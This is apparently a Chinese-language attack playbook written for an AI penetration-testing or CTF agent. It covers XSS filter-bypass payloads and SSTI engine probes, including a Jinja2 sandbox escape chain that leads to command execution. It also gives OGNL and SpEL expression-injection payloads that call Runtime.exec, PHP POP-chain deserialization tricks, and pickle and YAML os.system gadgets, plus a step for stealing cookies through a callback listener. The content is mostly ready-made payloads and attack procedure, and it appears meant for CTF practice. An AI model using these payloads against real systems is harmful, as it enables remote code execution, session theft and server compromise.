# XSS / SSTI / 反序列化专题兵器库（xss_ssti_deser）

本手册供 `search_docs` 按需检索，覆盖 XSS 过滤迭代、SSTI 沙箱逃逸与 Java/PHP/Python 反序列化。每节自成完整闭环，可直接指导工具参数与测试顺序。

## 服务端 XSS 迭代绕过与 batch_probe（XSS filter bypass batch_probe）
先用 `batch_probe(action="fuzz_payloads")` 一次并发提交 20~30 个变体并按「状态码/长度/特征」自动聚类：标签换型（`<script>`→`<img>`→`<svg>`→`<details open ontoggle>`→`<math>`→`<marquee>`）、事件换型（`onerror`→`onload`→`onanimationstart`→`ontoggle`）、变形（无引号、反斜杠、大小写混排、双重 URL 编码、HTML 实体、换行/制表符拆分 `<scr\tipt>`）。看聚类里哪组不触发过滤回显（Cross 31/32 类服务端常直接回显拦截提示或剥离结果）→ 针对存活上下文（属性逃逸/JS 字符串闭合/SVG 上下文）精调最终载荷。若目标是「外部 Admin Bot 访问链接」或「DOM XSS」才用 `callback_listener`/`browser_inspect` 收 Cookie，**服务端回显场景不要干等回调**。

## Jinja2 Twig SSTI 识别与沙箱逃逸（SSTI sandbox escape jinja2 twig）
引擎探针用 `batch_probe fuzz_payloads` 一次提交 `{{7*7}}`、`${7*7}`、`<%=7*7%>`、`#{7*7}`、`{{config}}`、`{{7*'7'}}`：回显 49/7777777 即定引擎（Jinja2/Twig/Freemarker/Pug/ERB）。Jinja2 沙箱绕过链：`{{''.__class__.__mro__[1].__subclasses__()}}` 找 `subprocess.Popen`/`os._wrap_close` → 下标实例化读命令回显；过滤点号/下划线时改用 `attr()`、`|attr('__class__')`、`request.args`/`request.values` 传参、`lipsum.__globals__`、`cycler.__init__.__globals__` 间接入链。命中后先读 `/etc/passwd` 或 `id` 验证再升级 RCE。

## Java OGNL SpEL 表达式注入（OGNL SpEL expression injection）
识别特征：参数报错含 `ognl.` / `NoSuchPropertyException` / `SpelEvaluationException` / 框架为 Struts2/Spring。OGNL 探针：`${7*7}`、`%{7*7}`、`#{7*7}`；受限环境绕过：`#context`、`#_memberAccess` 关闭安全限制、`@java.lang.Runtime@getRuntime().exec()`、静态方法替代（`@org.apache.commons.io.IOUtils@toString(...)`）、反射构造（`new javax.script.ScriptEngineManager().getEngineByName('js').eval(...)`）。SpEL 探针：`${T(java.lang.Runtime).getRuntime().exec('id')}`、`${''.getClass().forName('java.lang.Runtime')...}`。用 `batch_probe fuzz_payloads` 快速定位未禁用的表达式特征再手工收敛。

## PHP 反序列化 POP 链（PHP POP deserialization magic methods）
入口特征：Cookie/参数含 `O:数字:` 前缀序列化串或框架提示 `unserialize()`。魔术方法入口：`__wakeup`（CVE 绕过：改属性个数使 `__wakeup` 不执行）、`__destruct`/`__toString`/`__invoke` 链自动触发。构造：`python_exec` 生成精确长度 `O:ClassName:N:{...}` 串（私有/保护属性须 `\x00ClassName\x00prop` 并 URL 编码）；`phar://` 伪协议可在文件操作处触发反序列化。本地可用 `php` CLI 或反代测试验证 POP 链后再打目标。

## Python Pickle YAML 反序列化（pickle yaml deserialization green pickle）
识别特征：Base64 `gASV...`（pickle 魔数）、`yaml.load` 提示、Green pickle 类题型。先 `python_exec` 用 `pickletools.dis` 静态反汇编分析 opcode 白名单限制：`GLOBAL`/`REDUCE` 被禁时改用 `EXT`+`INST`+`BUILD`、嵌套属性查找（`getattr` 链）、`os.system` 经 `functools`/`subprocess` 间接调用构造 gadget；YAML 逃逸用 `!!python/object/apply:os.system` 或自定义 `__reduce__`。生成 payload 后本地同版本环境验证再提交。
